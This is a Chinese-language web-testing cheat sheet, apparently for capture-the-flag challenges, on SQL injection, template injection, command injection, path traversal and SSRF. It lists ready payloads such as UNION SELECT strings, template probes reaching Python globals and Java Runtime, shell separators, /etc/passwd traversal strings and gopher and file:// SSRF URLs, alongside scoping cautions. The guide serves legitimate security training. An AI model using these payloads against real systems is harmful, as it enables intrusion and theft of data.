# 10 输入处理类漏洞

适用：参数进入 SQL、模板、命令、文件路径、服务端请求。先用最小差异验证，再扩利用链。

## 1. SQL 注入

### 1.1 检测

对每个参数依次尝试：

```text
'
''
')
`
\
```

观察：SQL 报错、500、页面差异、登录绕过。不要一上来用 `OR 1=1` 堆 payload。

### 1.2 联合查询

先确定列数（`ORDER BY n` 或 `UNION SELECT 1,2,3...`），再回显位置：

```text
' UNION SELECT 1,2,3-- -
' UNION SELECT 1,@@version,3-- -
```

### 1.3 大小写处理边界

过滤器的大小写转换规则与数据库的大小写折叠规则不一定完全一致。可先用不含关键字的
探测串判断后端是否做了归一化，再决定是否值得深挖；不要默认两者等价。

### 1.4 盲注

- 布尔：`AND 1=1` / `AND 1=2` 的页面差异。
- 时间：`AND SLEEP(2)`（SQLite 用 `randomblob`，MySQL 用 `SLEEP`）。
- 报错：`extractvalue`、`updatexml`、`CAST`。

## 2. 模板与表达式注入

按技术栈尝试不同语法，只在参数确实进入模板时有效：

```text
{{7*7}}          # Jinja2/Twig/Handlebars
${7*7}           # Java EL/Spring/FreeMarker
#{7*7}           # SpEL（TemplateParserContext）
<%= 7*7 %>       # EJS/ERB
%{7*7}           # Ruby
```

命中后先枚举上下文对象与可用函数，再构造读取：

```text
{{config}} / {{self}} / {{cycler.__init__.__globals__}}
${T(java.lang.Runtime).getRuntime()}
<%= Object.keys(this) %>
```

注意：表达式白名单、关键字过滤、沙箱都可能存在。优先找题目允许的对象遍历/方法，
而不是通用 RCE。

## 3. 命令注入

### 3.1 分隔符

```text
;  |  ||  &  &&  $()  ``  %0a
```

### 3.2 参数数组与选项注入

如果后端用参数数组调用外部命令而不是拼 shell 字符串，`;`、`|` 这类分隔符不会生效，
但输入仍可能被当成命令自身的选项或额外参数。做法：先确认实际命令，再最小化地追加一个
无副作用参数，观察行为是否改变；不要一上来就读系统文件。

### 3.3 回显

优先用 `id`、`hostname`、`cat /etc/hostname` 这类无害命令验证；拿到执行权后再读配置/Flag。

## 4. 路径穿越与本地文件读取

```text
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
%2e%2e/%2e%2e/etc/passwd
....//....//etc/passwd
```

不同框架可能对 `%2e`、`%u002e`、重复解码、路径归一化有差异。若响应是文件下载，
检查 `Content-Disposition` 与文件名处理。

## 5. SSRF

参数像 URL 时，尝试：

```text
http://127.0.0.1:PORT/
http://localhost:PORT/
file:///etc/passwd
gopher://127.0.0.1:6379/_...
```

只访问本目标主机的回环地址与已分配端口；不要访问云元数据或外部网络。

## 6. 证据

- 请求原文（方法、路径、头、body）。
- 响应状态、关键字段、命中位置。
- 确认类型：回显 / 报错 / 时间差 / 状态码。
- 失败尝试也要记录，避免重复。
